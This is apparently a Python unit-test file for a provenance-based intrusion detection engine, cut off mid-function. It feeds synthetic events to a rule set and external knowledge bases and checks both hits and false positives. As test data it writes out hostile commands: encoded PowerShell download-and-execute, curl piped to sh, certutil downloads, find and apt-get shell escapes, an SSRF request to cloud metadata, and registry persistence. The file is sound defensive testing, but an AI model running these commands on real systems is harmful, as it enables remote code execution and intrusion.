"""C3-1 通用单元测试：静态命令解码、清洗后的核心规则集 rules_v2.yaml、新序列匹配器与外部结构化知识库/Sigma 匹配。

全部用例均使用脱离 A1—A3 的纯通用合成盲测数据，验证泛化能力、低误报与零过拟合。
"""

from __future__ import annotations

import base64
import json
from pathlib import Path

from submission_agent.provenance.detection.engine import load_ruleset, run_rule_detection
from submission_agent.provenance.detection.external_kb import load_external_rule_engine
from submission_agent.provenance.detection.ranking import _extract_compact_attrs
from submission_agent.provenance.ingestion.reader import RawRecord
from submission_agent.provenance.normalization.fields import (
    decode_command_line,
    enrich_compact_command_attrs,
    is_benign_readonly_ps_command,
)
from submission_agent.provenance.normalization.parsers.ecar import parse_ecar
from submission_agent.provenance.normalization.parsers.windows_xml import parse_windows_xml
from submission_agent.provenance.normalization.parsers.zeek import parse_zeek
from tests.unit.test_stage2_1_rules import _MiniFactDB


def _ps_b64(script: str) -> str:
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


def test_c31_1_static_command_decoder_and_compact_view_propagation() -> None:
    """验证 UTF-16LE/UTF-8 Base64、Unix base64 管道与 URL 静态解码，以及纯只读白名单抗绕过能力。"""
    benign_script = "Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 25"
    benign_cmd = f"powershell.exe -NoProfile -EncodedCommand {_ps_b64(benign_script)}"
    res_b = decode_command_line(benign_cmd)
    assert res_b.has_encoded is True
    assert res_b.decoded_text == benign_script
    assert res_b.is_benign_readonly is True

    # 企图用分号夹带第二阶段载荷或管道到 IEX 必须被判定为非纯只读
    sneaky_multi = "Get-Process; Start-Process C:\\Users\\Public\\payload.exe"
    assert is_benign_readonly_ps_command(sneaky_multi) is False
    sneaky_iex = "Get-Process | Invoke-Expression"
    assert is_benign_readonly_ps_command(sneaky_iex) is False
    sneaky_out = "Get-Process | Out-File C:\\Windows\\Temp\\p.txt"
    assert is_benign_readonly_ps_command(sneaky_out) is False

    mal_script = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.55/stage.ps1')"
    mal_cmd = f"powershell.exe -w hidden -enc {_ps_b64(mal_script)}"
    res_m = decode_command_line(mal_cmd)
    assert res_m.has_encoded is True
    assert res_m.decoded_text == mal_script
    assert res_m.is_benign_readonly is False

    # Linux echo | base64 -d
    ux_payload = "curl -s http://198.51.100.77/p.sh | sh"
    ux_b64 = base64.b64encode(ux_payload.encode("utf-8")).decode("ascii")
    res_u = decode_command_line(f"echo {ux_b64} | base64 -d | sh")
    assert res_u.has_encoded is True
    assert res_u.decoded_text == ux_payload
    assert res_u.is_benign_readonly is False

    # 紧凑属性视图（ranking/retrieval/audit 共用）正确透传 decoded_command_line
    compact = _extract_compact_attrs("SPAWN", {"command_line": benign_cmd})
    assert compact["decoded_command_line"] == benign_script
    assert compact["decoded_is_benign_readonly"] is True

    compact_mal: dict[str, object] = {}
    enrich_compact_command_attrs({"command_line": mal_cmd}, compact_mal)
    assert compact_mal["decoded_command_line"] == mal_script
    assert "decoded_is_benign_readonly" not in compact_mal


def test_c31_2_cleaned_rules_suppress_enterprise_fp_and_keep_true_attacks(tmp_path: Path) -> None:
    """验证 4+ 类高噪声规则清洗后对常规企业背景零误报，同时保留对真实攻击行为的高召回。"""
    db = _MiniFactDB(tmp_path / "provenance.sqlite")
    h1 = db.add_entity("HOST", "host:wks-clean", "wks-clean")
    u_usr = db.add_entity("USER", "user:corp\\jordan", "CORP\\jordan", attrs={"high_freq_system": False})

    p_exp = db.add_process(h1, 100, "C:\\Windows\\explorer.exe")
    p_ps = db.add_process(h1, 101, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
    p_svc = db.add_process(h1, 102, "C:\\Windows\\System32\\svchost.exe")
    p_dllhost = db.add_process(h1, 103, "C:\\Windows\\System32\\dllhost.exe")
    p_def = db.add_process(h1, 104, "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24010\\MsMpEng.exe")
    p_sidx = db.add_process(h1, 105, "C:\\Windows\\System32\\SearchIndexer.exe")
    p_spro = db.add_process(h1, 106, "C:\\Windows\\System32\\SearchProtocolHost.exe")
    p_thw = db.add_process(h1, 107, "C:\\Windows\\System32\\taskhostw.exe")
    p_lsass = db.add_process(h1, 108, "C:\\Windows\\System32\\lsass.exe")
    p_sshd = db.add_process(h1, 109, "/usr/sbin/sshd")
    p_bash = db.add_process(h1, 110, "/bin/bash")
    p_cmd = db.add_process(h1, 111, "C:\\Windows\\System32\\cmd.exe")
    p_evil = db.add_process(h1, 112, "C:\\Users\\jordan\\Downloads\\pkg\\runner.exe")
    p_dumper = db.add_process(h1, 113, "C:\\Users\\Public\\memgrab.exe")

    # 1. 编码 PowerShell：常规只读查询不误报，恶意下载执行必报
    e_ps_benign, _ = db.add_edge(
        "SPAWN",
        p_exp,
        p_ps,
        host_id=h1,
        start_us=10_000_000,
        attrs={"command_line": f"powershell.exe -EncodedCommand {_ps_b64('Get-ScheduledTask | Where-Object {$_.State -eq \"Ready\"}')}"},
    )
    e_ps_mal, _ = db.add_edge(
        "SPAWN",
        p_exp,
        p_ps,
        host_id=h1,
        start_us=11_000_000,
        attrs={"command_line": f"powershell.exe -EncodedCommand {_ps_b64('IEX (New-Object Net.WebClient).DownloadString(\"http://198.51.100.9/a.ps1\")')}"},
    )

    # 2. 注册表：默认 explorer.exe / SecurityHealthSystray / Defender 自身置 0 与维护排除 / 非服务影像键不误报；真实持久化与禁用防护必报
    r_tray = db.add_entity("REGISTRY", "reg:tray", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\SecurityHealthSystray")
    r_shell = db.add_entity("REGISTRY", "reg:shell", "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell")
    r_def_rt = db.add_entity("REGISTRY", "reg:defrt", "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring")
    r_def_ex = db.add_entity("REGISTRY", "reg:defex", "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\ProgramData\\Cache")
    r_evlog = db.add_entity("REGISTRY", "reg:evlog", "HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog\\Application\\MaxSize")
    r_svc_img = db.add_entity("REGISTRY", "reg:svcimg", "HKLM\\SYSTEM\\CurrentControlSet\\Services\\BadSvc\\ImagePath")

    e_reg_fp1, _ = db.add_edge("MODIFY_REGISTRY", p_dllhost, r_tray, host_id=h1, start_us=12_000_000, attrs={"details": "C:\\Windows\\System32\\SecurityHealthSystray.exe"})
    e_reg_fp2, _ = db.add_edge("MODIFY_REGISTRY", p_dllhost, r_shell, host_id=h1, start_us=13_000_000, attrs={"details": "explorer.exe"})
    e_reg_fp3, _ = db.add_edge("MODIFY_REGISTRY", p_def, r_def_rt, host_id=h1, start_us=14_000_000, attrs={"details": "DWORD (0x00000000)"})
    e_reg_fp4, _ = db.add_edge("MODIFY_REGISTRY", p_def, r_def_ex, host_id=h1, start_us=15_000_000, attrs={})
    e_reg_fp5, _ = db.add_edge("MODIFY_REGISTRY", p_dllhost, r_evlog, host_id=h1, start_us=16_000_000, attrs={"details": "DWORD (0x01400000)"})

    e_reg_tp1, _ = db.add_edge("MODIFY_REGISTRY", p_ps, r_def_rt, host_id=h1, start_us=17_000_000, attrs={"details": "DWORD (0x00000001)"})
    e_reg_tp2, _ = db.add_edge("MODIFY_REGISTRY", p_ps, r_svc_img, host_id=h1, start_us=18_000_000, attrs={"details": "C:\\Users\\Public\\svc.exe"})
    e_reg_tp3, _ = db.add_edge("MODIFY_REGISTRY", p_ps, r_shell, host_id=h1, start_us=19_000_000, attrs={"details": "explorer.exe, C:\\Users\\Public\\backdoor.exe"})

    # 3. 进程访问与远程线程：系统宿主 0x1010 / Defender / SearchIndexer 不误报；非授权进程必报
    e_open_fp, _ = db.add_edge("OPEN_PROCESS", p_svc, p_lsass, host_id=h1, start_us=20_000_000, attrs={"granted_access": "0x1010"})
    e_open_tp1, _ = db.add_edge("OPEN_PROCESS", p_dumper, p_lsass, host_id=h1, start_us=21_000_000, attrs={"granted_access": "0x1010"})
    e_open_tp2, _ = db.add_edge("OPEN_PROCESS", p_svc, p_lsass, host_id=h1, start_us=22_000_000, attrs={"granted_access": "0x1FFFFF"})

    e_rt_fp1, _ = db.add_edge("REMOTE_THREAD_CREATE", p_def, p_exp, host_id=h1, start_us=23_000_000)
    e_rt_fp2, _ = db.add_edge("REMOTE_THREAD_CREATE", p_sidx, p_spro, host_id=h1, start_us=24_000_000)
    e_rt_fp3, _ = db.add_edge("REMOTE_THREAD_CREATE", p_svc, p_thw, host_id=h1, start_us=25_000_000)
    e_rt_tp, _ = db.add_edge("REMOTE_THREAD_CREATE", p_dumper, p_exp, host_id=h1, start_us=26_000_000)

    # 4. 登录后拉起 Shell：sshd -> -bash 与 explorer -> cmd /d /k 不误报；非标准父进程拉起 cmd 必报
    sess1 = db.add_entity("SESSION", "sess:ssh1", "sess:ssh1", host_id=h1)
    sess2 = db.add_entity("SESSION", "sess:win1", "sess:win1", host_id=h1)
    sess3 = db.add_entity("SESSION", "sess:evil1", "sess:evil1", host_id=h1)
    db.add_edge("LOGIN", u_usr, sess1, host_id=h1, start_us=30_000_000, outcome="success")
    e_sh_fp1, _ = db.add_edge("SPAWN", p_sshd, p_bash, host_id=h1, session_id=sess1, start_us=31_000_000, attrs={"command_line": "-bash"})
    db.add_edge("LOGIN", u_usr, sess2, host_id=h1, start_us=32_000_000, outcome="success")
    e_sh_fp2, _ = db.add_edge("SPAWN", p_exp, p_cmd, host_id=h1, session_id=sess2, start_us=33_000_000, attrs={"command_line": "C:\\Windows\\System32\\cmd.exe /d /k"})
    db.add_edge("LOGIN", u_usr, sess3, host_id=h1, start_us=34_000_000, outcome="success")
    e_sh_tp, _ = db.add_edge("SPAWN", p_evil, p_cmd, host_id=h1, session_id=sess3, start_us=35_000_000, attrs={"command_line": "cmd.exe /c whoami"})

    # 5. Web 常规健康检查客户端与 Kerberos 基础设施 ldap RC4 不误报
    fl = db.add_entity("FLOW", "flow:w1", "flow:w1")
    u_ok = db.add_entity("URL", "url:ok", "web/api/v1/status")
    e_web_fp, _ = db.add_edge("HTTP_REQUEST", fl, u_ok, host_id=h1, start_us=40_000_000, attrs={"method": "GET", "uri": "/api/v1/status", "user_agent": "Wget/1.21.3"})
    svc_ldap = db.add_entity("SERVICE", "svc:ldap", "ldap/DC-01")
    e_krb_fp, _ = db.add_edge("SERVICE_TICKET", u_usr, svc_ldap, host_id=h1, start_us=41_000_000, outcome="success", attrs={"ticket_encryption_type": "0x17"})

    # 6. Linux 备份重定向 > /tmp/db.sql 不误报；直接执行 /tmp/.beacon 必报
    c_dump = db.add_entity("COMMAND", "cmd:dump", "mysqldump app > /tmp/app_backup.sql")
    e_lnx_fp, _ = db.add_edge("EXEC_COMMAND_OBSERVED", u_usr, c_dump, host_id=h1, start_us=42_000_000, attrs={"command_line": "mysqldump app > /tmp/app_backup.sql"})
    p_beacon = db.add_process(h1, 114, "/tmp/.hidden_beacon")
    e_lnx_tp, _ = db.add_edge("SPAWN", p_bash, p_beacon, host_id=h1, start_us=43_000_000, attrs={"command_line": "/tmp/.hidden_beacon -d"})

    db_path = db.finalize()
    hits, _ = run_rule_detection(db_path, feature_version="v2", persist=False)
    hit_pairs = {(h.anchor_edge_id, h.rule_id) for h in hits}
    hit_eids = {h.anchor_edge_id for h in hits}

    # 全部企业良性背景边不得命中任何规则
    for fp_eid in (
        e_ps_benign,
        e_reg_fp1,
        e_reg_fp2,
        e_reg_fp3,
        e_reg_fp4,
        e_reg_fp5,
        e_open_fp,
        e_rt_fp1,
        e_rt_fp2,
        e_rt_fp3,
        e_sh_fp1,
        e_sh_fp2,
        e_web_fp,
        e_krb_fp,
        e_lnx_fp,
    ):
        assert fp_eid not in hit_eids, f"良性边 {fp_eid} 发生了误报: {[h.rule_id for h in hits if h.anchor_edge_id == fp_eid]}"

    # 全部真实攻击行为边必须精准命中
    assert (e_ps_mal, "exec_encoded_or_obfuscated_command") in hit_pairs
    assert (e_reg_tp1, "reg_persistence_or_defense_modify") in hit_pairs
    assert (e_reg_tp2, "reg_persistence_or_defense_modify") in hit_pairs
    assert (e_reg_tp3, "reg_persistence_or_defense_modify") in hit_pairs
    assert (e_open_tp1, "proc_open_sensitive_process") in hit_pairs
    assert (e_open_tp2, "proc_open_sensitive_process") in hit_pairs
    assert (e_rt_tp, "proc_remote_thread_create") in hit_pairs
    assert (e_sh_tp, "pattern_login_then_suspicious_spawn") in hit_pairs
    assert (e_lnx_tp, "exec_linux_hidden_or_suspicious_binary") in hit_pairs


def test_c31_3_blind_spots_network_dirs_sideloading_and_tls_cert_pattern(tmp_path: Path) -> None:
    """验证 4 类通用盲区补齐：CONNECT_ATTEMPT/NETWORK_CONNECT、用户落地目录、DLL 侧载与无 SNI TLS+异常证书匹配器。"""
    db = _MiniFactDB(tmp_path / "provenance.sqlite")
    h1 = db.add_entity("HOST", "host:wks-blind", "wks-blind")

    p_exp = db.add_process(h1, 200, "C:\\Windows\\explorer.exe")
    p_dl = db.add_process(h1, 201, "C:\\Users\\sam\\Downloads\\report_app\\viewer.exe")
    p_mail = db.add_process(h1, 202, "C:\\Program Files\\Mail\\EdgeTransport.exe")

    # 1. Downloads 目录启动 + 未签名 DLL 侧加载（验证 signed='false' 字符串修复！）
    e_dl_spawn, _ = db.add_edge("SPAWN", p_exp, p_dl, host_id=h1, start_us=100_000_000)
    f_dll = db.add_entity("FILE", "file:dl_ver", "C:\\Users\\sam\\Downloads\\report_app\\version.dll", host_id=h1)
    e_sideload, _ = db.add_edge(
        "LOAD_MODULE",
        p_dl,
        f_dll,
        host_id=h1,
        start_us=101_000_000,
        attrs={"signed": "false", "signature_status": "Unsigned"},
    )
    f_sys_dll = db.add_entity("FILE", "file:sys_ver", "C:\\Windows\\System32\\version.dll", host_id=h1)
    e_sys_load, _ = db.add_edge(
        "LOAD_MODULE",
        p_exp,
        f_sys_dll,
        host_id=h1,
        start_us=102_000_000,
        attrs={"signed": "true", "signature_status": "Valid"},
    )

    # 2. CONNECT_ATTEMPT 与 Zeek NETWORK_CONNECT (attrs.flow) 外联公网非标端口命中；SMTP 25 端口不误报
    fl_c2 = db.add_entity("FLOW", "flow:c2", "flow:c2")
    ep_src = db.add_entity("ENDPOINT", "ep:src", "10.0.0.5:51234", attrs={"ip": "10.0.0.5", "port": 51234})
    ep_dst = db.add_entity("ENDPOINT", "ep:dst", "198.51.100.42:8443", attrs={"ip": "198.51.100.42", "port": 8443})
    e_conn_att, _ = db.add_edge(
        "CONNECT_ATTEMPT",
        p_dl,
        fl_c2,
        host_id=h1,
        flow_id=fl_c2,
        start_us=103_000_000,
        attrs={"src_ip": "10.0.0.5", "dst_ip": "198.51.100.42", "dst_port": 8443, "direction": "outbound"},
    )
    e_zeek_conn, _ = db.add_edge(
        "NETWORK_CONNECT",
        ep_src,
        ep_dst,
        flow_id=fl_c2,
        start_us=103_005_000,
        attrs={
            "local_orig": True,
            "local_resp": False,
            "flow": {"src_ip": "10.0.0.5", "src_port": 51234, "dst_ip": "198.51.100.42", "dst_port": 8443, "proto": "tcp"},
        },
    )
    fl_smtp = db.add_entity("FLOW", "flow:smtp", "flow:smtp")
    e_smtp_fp, _ = db.add_edge(
        "CONNECT",
        p_mail,
        fl_smtp,
        host_id=h1,
        start_us=104_000_000,
        attrs={"dst_ip": "40.107.22.53", "dst_port": 25, "direction": "outbound"},
    )

    # 3. 无 SNI TLS + 裸 IP 自签名证书序列匹配；正常带 SNI + 企业 CA 根证书不误报
    ev_tls = db.add_entity("EVENT", "ev:tls1", "TLS_HANDSHAKE")
    nf_cert = db.add_entity("NETWORK_FILE", "nf:F_C2_CERT", "F_C2_CERT")
    cert_ent = db.add_entity("CERTIFICATE", "cert:c2", "CN=198.51.100.42")
    e_tls_bad, _ = db.add_edge(
        "TLS_HANDSHAKE",
        fl_c2,
        ev_tls,
        flow_id=fl_c2,
        start_us=103_010_000,
        attrs={"version": "TLSv12", "established": True, "cert_chain_fuids": ["F_C2_CERT"]},
    )
    e_cert_bad, _ = db.add_edge(
        "CERT_OBSERVED",
        nf_cert,
        cert_ent,
        flow_id=fl_c2,
        start_us=103_012_000,
        attrs={
            "id": "F_C2_CERT",
            "fingerprint": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            "subject": "CN=198.51.100.42",
            "issuer": "CN=198.51.100.42",
        },
    )

    fl_ok = db.add_entity("FLOW", "flow:oktls", "flow:oktls")
    nf_ok = db.add_entity("NETWORK_FILE", "nf:F_OK_CERT", "F_OK_CERT")
    cert_ca = db.add_entity("CERTIFICATE", "cert:ca", "CN=Enterprise Root CA")
    e_tls_ok, _ = db.add_edge(
        "TLS_HANDSHAKE",
        fl_ok,
        ev_tls,
        flow_id=fl_ok,
        start_us=105_000_000,
        attrs={"version": "TLSv13", "server_name": "updates.example.org", "established": True, "cert_chain_fuids": ["F_OK_CERT"]},
    )
    e_cert_ca, _ = db.add_edge(
        "CERT_OBSERVED",
        nf_ok,
        cert_ca,
        flow_id=fl_ok,
        start_us=105_002_000,
        attrs={
            "id": "F_OK_CERT",
            "fingerprint": "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
            "subject": "CN=Enterprise Root CA, O=Corp IT",
            "issuer": "CN=Enterprise Root CA, O=Corp IT",
            "basic_constraints_ca": True,
        },
    )

    db_path = db.finalize()
    hits, _ = run_rule_detection(db_path, feature_version="v2", persist=False)
    hit_pairs = {(h.anchor_edge_id, h.rule_id) for h in hits}
    hit_eids = {h.anchor_edge_id for h in hits}

    assert (e_dl_spawn, "exec_from_writable_temp_dir") in hit_pairs
    assert (e_sideload, "file_unsigned_or_temp_module_load") in hit_pairs
    assert (e_sideload, "file_dll_sideloading_nonstandard_dir") in hit_pairs
    assert (e_sideload, "kb_hijacklibs_dll_sideload") in hit_pairs
    assert (e_conn_att, "net_outbound_public_nonstandard_port") in hit_pairs
    assert (e_conn_att, "net_script_or_temp_process_outbound") in hit_pairs
    assert (e_zeek_conn, "net_outbound_public_nonstandard_port") in hit_pairs
    assert (e_cert_bad, "net_cert_self_signed_or_ip_cn") in hit_pairs
    assert (e_tls_bad, "pattern_tls_no_sni_anomalous_cert") in hit_pairs

    pat_hit = next(h for h in hits if h.anchor_edge_id == e_tls_bad and h.rule_id == "pattern_tls_no_sni_anomalous_cert")
    assert e_cert_bad in pat_hit.support_edge_ids

    assert e_sys_load not in hit_eids
    assert e_smtp_fp not in hit_eids
    assert e_tls_ok not in hit_eids
    assert e_cert_ca not in hit_eids


def test_c31_4_external_kb_all_8_knowledge_bases_and_sigma_adapter(tmp_path: Path) -> None:
    """验证从 docs/rules.zip 结构化编译出的外部知识库（8 类 KB + 跨 OS Sigma）正/负例与消融开关。"""
    ext = load_external_rule_engine()
    assert ext is not None
    assert ext.sigma_rule_count >= 2000
    assert len(ext.hijacklibs) >= 500
    assert len(ext.loldrivers_hashes) >= 6000
    assert len(ext.sslbl_cert_sha1) >= 6000
    assert ext.is_benign_domain("www.google.com") is True

    # 从真实加载的知识库中抽取确定性样本（不硬编码训练集 IOC）
    sample_drv_algo, sample_drv_hash = next(iter(ext.loldrivers_hashes.keys())).split(":", 1)
    sample_sslbl_fp = next(iter(ext.sslbl_cert_sha1.keys()))
    sample_sslbl_ja3 = next(iter(ext.sslbl_ja3.keys()))
    sample_c2_ip = next(iter(ext.sigbase_c2_ips))
    sample_c2_dom = next(iter(ext.sigbase_c2_domains))
    sample_rmm_exe = "anydesk.exe" if "anydesk.exe" in ext.lolrmm_exes else next(iter(ext.lolrmm_exes.keys()))

    db = _MiniFactDB(tmp_path / "provenance.sqlite")
    h1 = db.add_entity("HOST", "host:srv-kb", "srv-kb")
    p_exp = db.add_process(h1, 300, "C:\\Windows\\explorer.exe")
    p_sys = db.add_process(h1, 301, "C:\\Windows\\System32\\services.exe")
    p_np_dev = db.add_process(h1, 302, "\\Device\\HarddiskVolume1\\Windows\\System32\\notepad.exe")
    p_rmm = db.add_process(h1, 303, f"C:\\Users\\ops\\{sample_rmm_exe}")
    p_dwm = db.add_process(h1, 304, "C:\\Windows\\System32\\dwm.exe")
    p_certutil = db.add_process(h1, 305, "C:\\Windows\\System32\\certutil.exe")
    p_edge = db.add_process(h1, 306, "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe")
    p_find = db.add_process(h1, 307, "/usr/bin/find")
    p_apt = db.add_process(h1, 308, "/usr/bin/apt-get")
    p_bash = db.add_process(h1, 309, "/bin/bash")

    # 1. BYOVD 驱动哈希
    f_drv = db.add_entity("FILE", "file:drv", "C:\\Windows\\System32\\drivers\\vuln.sys", host_id=h1)
    e_drv, _ = db.add_edge(
        "LOAD_MODULE",
        p_sys,
        f_drv,
        host_id=h1,
        start_us=10_000_000,
        attrs={"hashes": f"{sample_drv_algo.upper()}={sample_drv_hash}"},
    )

    # 2. SSLBL 恶意证书 SHA1 + JA3
    nf1 = db.add_entity("NETWORK_FILE", "nf:1", "F1")
    cert1 = db.add_entity("CERTIFICATE", "cert:1", "CN=mal")
    fl1 = db.add_entity("FLOW", "fl:1", "fl:1")
    ev1 = db.add_entity("EVENT", "ev:1", "TLS")
    e_sslbl_cert, _ = db.add_edge("CERT_OBSERVED", nf1, cert1, start_us=11_000_000, attrs={"fingerprint": sample_sslbl_fp, "subject": "CN=x", "issuer": "CN=y"})
    e_sslbl_ja3, _ = db.add_edge("TLS_HANDSHAKE", fl1, ev1, start_us=12_000_000, attrs={"version": "TLSv13", "server_name": "cdn.example.net", "ja3": sample_sslbl_ja3})

    # 3. LOLRMM 正例 (anydesk.exe) 与负例 (系统 dwm.exe 不误报)
    e_rmm_pos, _ = db.add_edge("SPAWN", p_exp, p_rmm, host_id=h1, start_us=13_000_000)
    e_dwm_neg, _ = db.add_edge("SPAWN", p_sys, p_dwm, host_id=h1, start_us=14_000_000)

    # 4. Signature-Base C2 IP 与 C2 域名
    e_c2_ip, _ = db.add_edge("CONNECT", p_edge, fl1, host_id=h1, start_us=15_000_000, attrs={"dst_ip": sample_c2_ip, "dst_port": 443, "direction": "outbound"})
    d_c2 = db.add_entity("DOMAIN", f"dom:{sample_c2_dom}", sample_c2_dom)
    e_c2_dom, _ = db.add_edge("DNS_QUERY", fl1, d_c2, start_us=16_000_000, attrs={"query": sample_c2_dom, "qtype_name": "A"})

    # 5. OWASP CRS SSRF/LFI
    u_ssrf = db.add_entity("URL", "url:ssrf", "http://web/proxy?url=http://169.254.169.254/latest/meta-data/")
    e_owasp, _ = db.add_edge("HTTP_REQUEST", fl1, u_ssrf, start_us=17_000_000, attrs={"method": "GET", "uri": "/proxy?url=http://169.254.169.254/latest/meta-data/"})

    # 6. LOLBAS & GTFOBins 滥用正例 vs 浏览器/普通 find 负例
    e_lolbas_pos, _ = db.add_edge("SPAWN", p_exp, p_certutil, host_id=h1, start_us=18_000_000, attrs={"command_line": "certutil.exe -urlcache -split -f http://203.0.113.1/a.bin"})
    e_edge_neg, _ = db.add_edge("SPAWN", p_exp, p_edge, host_id=h1, start_us=19_000_000, attrs={"command_line": "msedge.exe https://docs.example.org"})
    e_gtfo_pos, _ = db.add_edge("SPAWN", p_bash, p_find, host_id=h1, start_us=20_000_000, attrs={"command_line": "find /tmp -exec /bin/sh \\;"})
    e_gtfo_neg, _ = db.add_edge("SPAWN", p_bash, p_find, host_id=h1, start_us=21_000_000, attrs={"command_line": "find /var/log -name *.log"})

    # 7. Sigma 跨 OS 规则：Windows \Device\HarddiskVolume1\...\notepad.exe 外联 + Linux apt-get Pre-Invoke 提权
    e_sigma_win, _ = db.add_edge("CONNECT", p_np_dev, fl1, host_id=h1, start_us=22_000_000, attrs={"dst_ip": "10.0.0.9", "dst_port": 443, "direction": "outbound"})
    e_sigma_lnx, _ = db.add_edge("SPAWN", p_bash, p_apt, host_id=h1, start_us=23_000_000, attrs={"command_line": "apt-get update -o APT::Update::Pre-Invoke::=/bin/sh"})

    db_path = db.finalize()
    hits, rep = run_rule_detection(db_path, feature_version="v2", persist=False)
    hit_pairs = {(h.anchor_edge_id, h.rule_id) for h in hits}
    hit_eids = {h.anchor_edge_id for h in hits}

    assert "external_rules_v2" in rep.ruleset_version
    assert (e_drv, "kb_loldrivers_byovd_hash") in hit_pairs
    assert (e_sslbl_cert, "kb_sslbl_malicious_cert") in hit_pairs
    assert (e_sslbl_ja3, "kb_sslbl_malicious_ja3") in hit_pairs
    assert (e_rmm_pos, "kb_lolrmm_tool_execution") in hit_pairs
    assert (e_c2_ip, "kb_sigbase_c2_ip") in hit_pairs
    assert (e_c2_dom, "kb_sigbase_c2_domain") in hit_pairs
    assert (e_owasp, "kb_owasp_crs_web_exploit") in hit_pairs
    assert (e_lolbas_pos, "kb_lolbas_command_abuse") in hit_pairs
    assert (e_gtfo_pos, "kb_gtfobins_command_abuse") in hit_pairs
    assert any(h.anchor_edge_id == e_sigma_win and h.rule_id.startswith("ext_sigma_") for h in hits)
    assert any(h.anchor_edge_id == e_sigma_lnx and h.rule_id.startswith("ext_sigma_") for h in hits)

    # 负例不得误报
    assert e_dwm_neg not in hit_eids
    assert e_edge_neg not in hit_eids
    assert e_gtfo_neg not in hit_eids

    # 消融验证：enable_external_kb=False 仅执行核心 YAML 规则
    hits_core_only, rep_core = run_rule_detection(db_path, feature_version="v2", enable_external_kb=False, persist=False)
    assert rep_core.ruleset_version == "v2"
    assert not any(h.rule_id.startswith(("kb_", "ext_sigma_")) for h in hits_core_only)


def test_c31_5_parser_field_completeness_and_v1_ablation_compatibility() -> None:
    """验证 Sysmon/ECAR/Zeek 新增透传字段与 rules_v1.yaml 向后兼容消融能力。"""
    xml_ev1 = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID><TimeCreated SystemTime="2025-03-01T10:00:00.000000Z"/><Computer>wks-01</Computer><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
      <EventData>
        <Data Name="ProcessGuid">{11111111-1111-1111-1111-111111111111}</Data>
        <Data Name="ProcessId">4100</Data>
        <Data Name="Image">C:\\Temp\\renamed.exe</Data>
        <Data Name="OriginalFileName">CertUtil.exe</Data>
        <Data Name="CommandLine">renamed.exe -urlcache -f http://198.51.100.1/x</Data>
        <Data Name="ParentProcessGuid">{22222222-2222-2222-2222-222222222222}</Data>
        <Data Name="ParentProcessId">1200</Data>
        <Data Name="ParentImage">C:\\Windows\\System32\\cmd.exe</Data>
        <Data Name="ParentCommandLine">cmd.exe /c run.bat</Data>
      </EventData>
    </Event>"""
    cands = parse_windows_xml(
        RawRecord(
            filepath="data/wks-01/sysmon.xml",
            record_index=1,
            source="WINDOWS_SYSMON",
            raw_text=xml_ev1,
            physical_ids=["p1"],
        )
    )
    assert cands[0].attributes["original_file_name"] == "CertUtil.exe"
    assert cands[0].attributes["parent_command_line"] == "cmd.exe /c run.bat"

    ecar_reg = json.dumps(
        {
            "id": "e-reg-1",
            "hostname": "wks-01",
            "timestamp_ms": 1740823200000,
            "object": "REGISTRY",
            "action": "MODIFY",
            "actorID": "p-1",
            "objectID": "r-1",
            "pid": 100,
            "properties": {
                "image_path": "C:\\Windows\\System32\\reg.exe",
                "registry_key": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Test",
                "registry_value": "C:\\Users\\Public\\persist.exe",
            },
        }
    )
    ec_cands = parse_ecar(
        RawRecord(
            filepath="data/wks-01/ecar.json",
            record_index=1,
            source="ECAR",
            raw_text=ecar_reg,
            physical_ids=["p2"],
        )
    )
    assert ec_cands[0].attributes["details"] == "C:\\Users\\Public\\persist.exe"

    zeek_ssl = json.dumps(
        {
            "ts": 1740823200.5,
            "uid": "Ctest1",
            "id.orig_h": "10.0.0.5",
            "id.orig_p": 50000,
            "id.resp_h": "198.51.100.10",
            "id.resp_p": 443,
            "version": "TLSv12",
            "established": True,
            "ja3": "b386946a5a44d1ddcc843bc75336dfce",
            "validation_status": "self signed certificate",
        }
    )
    z_cands = parse_zeek(
        RawRecord(
            filepath="data/zeek/ssl.json",
            record_index=1,
            source="ZEEK_SSL",
            raw_text=zeek_ssl,
            physical_ids=["p3"],
        )
    )
    assert z_cands[0].attributes["ja3"] == "b386946a5a44d1ddcc843bc75336dfce"
    assert z_cands[0].attributes["validation_status"] == "self signed certificate"

    # v1 与 v2 两份规则集均可正常加载
    v2_cfg = load_ruleset()
    assert v2_cfg.ruleset_version == "v2"
    v1_cfg = load_ruleset(Path(__file__).resolve().parents[2] / "submission_agent" / "provenance" / "configs" / "rules_v1.yaml")
    assert v1_cfg.ruleset_version == "v1"


def test_v4_shadow_read_only_does_not_fire_high_impact_cmd(tmp_path: Path) -> None:
    """孤立只读 `cat /etc/shadow` 不应命中 severity=84 的 exec_powershell_scriptblock_or_impact_cmd；
    而主动打包/复制/管道外传 `/etc/shadow`（如 tar/base64/管道）应精准命中。"""
    db = _MiniFactDB(tmp_path / "shadow_fp.sqlite")
    h1 = db.add_entity("HOST", "host:lnx", "app-lnx-02")
    p_bash = db.add_entity("PROCESS", "proc:bash", "/bin/bash", host_id=h1)
    p_cat = db.add_entity("PROCESS", "proc:cat", "/usr/bin/cat", host_id=h1)
    p_tar = db.add_entity("PROCESS", "proc:tar", "/usr/bin/tar", host_id=h1)

    e_readonly, _ = db.add_edge(
        "SPAWN",
        p_bash,
        p_cat,
        host_id=h1,
        start_us=100_000_000,
        attrs={"effective_command_line": "cat /etc/shadow"},
    )
    e_stage, _ = db.add_edge(
        "EXEC_COMMAND_OBSERVED",
        p_bash,
        p_tar,
